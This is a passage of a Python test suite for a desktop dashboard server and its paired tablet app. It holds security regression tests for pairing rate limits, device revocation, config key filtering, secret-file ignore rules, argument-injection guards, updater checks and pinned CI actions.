    monkeypatch.setitem(server.config, "weather_city", "Pristina")
    monkeypatch.setattr(server.REQ_SESSION, "get", lambda url, **kw: asked.append(url) or Res())
    monkeypatch.setattr(server, "weather_update_event", None, raising=False)
    monkeypatch.setattr(server, "WEATHER_CACHE_FILE", "/nonexistent/weather_cache.json")
    monkeypatch.setattr(server, "last_weather_data", {"timestamp": 0})
    task = None

    async def once():
        nonlocal task
        task = asyncio.ensure_future(server.fetch_weather())
        for _ in range(50):
            await asyncio.sleep(0.01)
            if asked:
                break
        task.cancel()

    asyncio.run(once())
    assert asked and asked[0].startswith("https://api.openweathermap.org/")


# ── Audit #22: one LAN address cannot use up pairing for everyone ─────────────

def test_one_address_opening_and_cancelling_is_limited_alone():
    now = [0.0]

    async def run():
        p = security.PairingRequests(clock=lambda: now[0])
        for i in range(security.PAIR_PER_IP_MAX):
            p.close(p.open("192.168.0.66", "x"))          # open, then cancel at once
            now[0] += 1
        with pytest.raises(security.PairingRefused) as e:
            p.open("192.168.0.66", "x")
        assert e.value.reason == "rate_limited"
        assert p.open("192.168.0.70", "Tablet")            # someone else can still pair
        now[0] += security.PAIR_RATE_WINDOW_S
        assert p.open("192.168.0.66", "x")                 # after the window, again

    asyncio.run(run())


def test_pairing_requests_wake_the_window_at_most_every_so_often(monkeypatch):
    woken = []
    monkeypatch.setattr(server._desktop_module, "wakeup", lambda: woken.append(1))
    clock = [1000.0]
    monkeypatch.setattr(server.time, "monotonic", lambda: clock[0])
    monkeypatch.setattr(server, "_last_pair_wakeup", float("-inf"), raising=False)
    server._wake_for_pairing()
    server._wake_for_pairing()
    clock[0] += server.PAIR_WAKEUP_EVERY_S + 1
    server._wake_for_pairing()
    assert len(woken) == 2


def test_tablets_power_off_only_while_the_pc_allows_it(app, monkeypatch):
    calls = []

    async def fake(ws, action):
        calls.append(action)
    monkeypatch.setattr(server, "_handle_action", fake)
    token = _paired_token()
    monkeypatch.setitem(server.config, "device_power_off", False)
    with _device(app, token) as dev:
        dev.send_json({"type": "action", "data": "sys_power_off"})
        assert _receive_until(dev, "refused")["data"] == {"action": "action:sys_power_off", "reason": "disabled"}
    monkeypatch.setitem(server.config, "device_power_off", True)
    assert server.DEFAULT_CONFIG["device_power_off"] is True
    assert "device_power_off" in server.DEVICE_CFG_KEYS


# ── Audit #24 / H2: how many sockets a device keeps; revocation is not held up ─

def test_one_device_cannot_hold_more_than_a_few_sockets(app):
    token = _paired_token()
    with contextlib.ExitStack() as stack:
        for _ in range(server.MAX_SOCKETS_PER_DEVICE):
            stack.enter_context(_device(app, token))
        with _peer(app, LAN_PEER), app.websocket_connect(WS_URL, headers=APK_ORIGIN) as extra:
            extra.send_json({"type": "auth", "token": token})
            assert extra.receive_json()["type"] == "auth_ok"
            assert _closed_with(extra) == server.WS_CLOSE_TRY_LATER
        # Another device, and the PC, still get in.
        stack.enter_context(_device(app, _paired_token("Other")))
        stack.enter_context(_peer(app, LOOPBACK))       # the device contexts left the LAN address set
        stack.enter_context(_admin(app))


def test_revoking_does_not_wait_behind_device_work(app, monkeypatch):
    """The shared thread pool busy with device handlers must not hold up a revoke."""
    import concurrent.futures
    import time as _time
    token = _paired_token()
    device_id = server.paired_devices.verify(token)["id"]
    busy = concurrent.futures.ThreadPoolExecutor(max_workers=1)
    blocker = threading.Event()

    async def scenario():
        loop = asyncio.get_running_loop()
        loop.set_default_executor(busy)
        loop.run_in_executor(None, blocker.wait)               # every default worker taken
        start = _time.monotonic()
        try:
            await asyncio.wait_for(server._revoke_device(device_id, server.WS_CLOSE_UNAUTHORIZED, "revoked"), 2)
        finally:
            blocker.set()                                     # asyncio.run waits for the pool at its end
        return _time.monotonic() - start

    try:
        assert asyncio.run(scenario()) < 1.0
    finally:
        blocker.set()
        busy.shutdown(wait=False)
    assert server.paired_devices.get(device_id) is None


def test_a_device_revoked_while_its_socket_was_joining_is_closed(app, monkeypatch):
    token = _paired_token()
    real_add = server.ws_manager.add

    def add_then_revoke(client):
        real_add(client)
        if client.device_id:
            server.paired_devices.revoke(client.device_id)     # removed on the PC in that moment
    monkeypatch.setattr(server.ws_manager, "add", add_then_revoke)
    with _peer(app, LAN_PEER), app.websocket_connect(WS_URL, headers=APK_ORIGIN) as ws:
        ws.send_json({"type": "auth", "token": token})
        assert ws.receive_json()["type"] == "auth_ok"
        assert _closed_with(ws) == server.WS_CLOSE_UNAUTHORIZED


# ── H26: no API docs; save_config takes only settings it knows ────────────────

def test_api_docs_are_not_served(app):
    for path in ("/openapi.json", "/docs", "/redoc"):
        assert app.get(path).status_code == 404, path


def test_save_config_drops_keys_it_does_not_know(app):
    with _admin(app) as ws:
        ws.send_json({"type": "save_config", "data": {"disc_token": "forged", "made_up": 1, "idle_dim_min": 10}})
        _receive_until(ws, "config_sync")
    assert server.config.get("disc_token") != "forged" and "made_up" not in server.config
    assert server.config["idle_dim_min"] == 10


def test_gitignore_keeps_secrets_out():
    text = (Path(__file__).resolve().parent.parent / ".gitignore").read_text(encoding="utf-8")
    for pattern in (".env", "*.pem", "*.key", "*.jks", "*.p12", "paired_devices.json", "local_control.token",
                    "spotify_token.json", "wow_characters.json", "android-release.properties", "admin_session.key"):
        assert pattern in text.split(), pattern


def test_uvicorn_trusts_no_forwarded_headers():
    src = (Path(__file__).resolve().parent.parent / "server.py").read_text(encoding="utf-8")
    assert src.count("proxy_headers=False") == 2       # the server and --reload (H1)


def test_port_and_desktop_entry_names_are_never_options():
    """H7: a PipeWire port or a .desktop name starting with "-" stays a name."""
    src = (Path(__file__).resolve().parent.parent / "server.py").read_text(encoding="utf-8")
    assert '["pw-link", "-d", "--", current_src_port, dest_port]' in src and '["pw-link", "--", src, dest_port]' in src
    assert src.count('_popen(["gtk-launch", "--", entry])') == 2 and '["gtk-launch", entry]' not in src


def test_removing_a_device_voids_the_signed_cover_and_icon_urls(app):
    """H4: a revoked tablet's old cover / icon URLs stop working, not only after the next track."""
    with patch("server.media_module.get_cover", return_value=(b"\x89PNG\r\n\x1a\n", "image/png")):
        signed = server._signed_media({"art_url": "/api/local_art?h=abc"})["art_url"]
        assert app.get(signed).status_code == 200
        icon_k = server._sign_icon("firefox")
        device_id = server.paired_devices.verify(_paired_token())["id"]
        asyncio.run(server._revoke_device(device_id, server.WS_CLOSE_UNAUTHORIZED, "revoked"))
        assert app.get(signed).status_code == 404
        assert server._sign_icon("firefox") != icon_k


def test_the_app_updater_fails_closed_on_what_it_cannot_check():
    """H12: no signers on Android 9+, a version that is not the tag, a failed check's file."""
    java = (ANDROID / "src/dev/touchdashboard/app/AppUpdater.java").read_text(encoding="utf-8")
    assert "theirs.isEmpty() && Build.VERSION.SDK_INT >= Build.VERSION_CODES.P" in java
    assert '("v" + archive.versionName).equals(tag)' in java
    assert "apk.delete();                   // never left behind" in java


def test_release_scripts_check_what_they_use():
    """H25: release.sh validates its version and stops on a failed upload; setup.sh checks the APK."""
    root = Path(__file__).resolve().parent.parent
    release = (root / "scripts/release.sh").read_text(encoding="utf-8")
    assert '"$VERSION" =~ ^v[0-9]+\\.[0-9]+\\.[0-9]+$' in release
    assert "data['desktop_version'] = '$VERSION'" not in release and 'python3 - "$VERSION" "$BUMP_APK"' in release
    assert 'is incomplete.${NC}" >&2\n        exit 1' in release
    setup = (root / "scripts/setup.sh").read_text(encoding="utf-8")
    get_apk = setup[setup.index("get_apk() {"):]
    assert 'r.get("prerelease")' in get_apk and "sha256sum -c" in get_apk
    iss = (root / "packaging/windows/Detent.iss").read_text(encoding="utf-8")
    assert "{sys}\\netsh.exe advfirewall" in iss and " netsh advfirewall" not in iss.replace("\\netsh.exe advfirewall", "")


def test_workflow_actions_are_pinned_to_commits():
    """H24: a moved tag cannot change what runs with the release's write token."""
    for wf in (Path(__file__).resolve().parent.parent / ".github" / "workflows").glob("*.yml"):
        for uses in re.findall(r"uses:\s*(\S+)", wf.read_text(encoding="utf-8")):
            assert re.fullmatch(r"[\w.-]+/[\w.-]+@[0-9a-f]{40}", uses), (wf.name, uses)
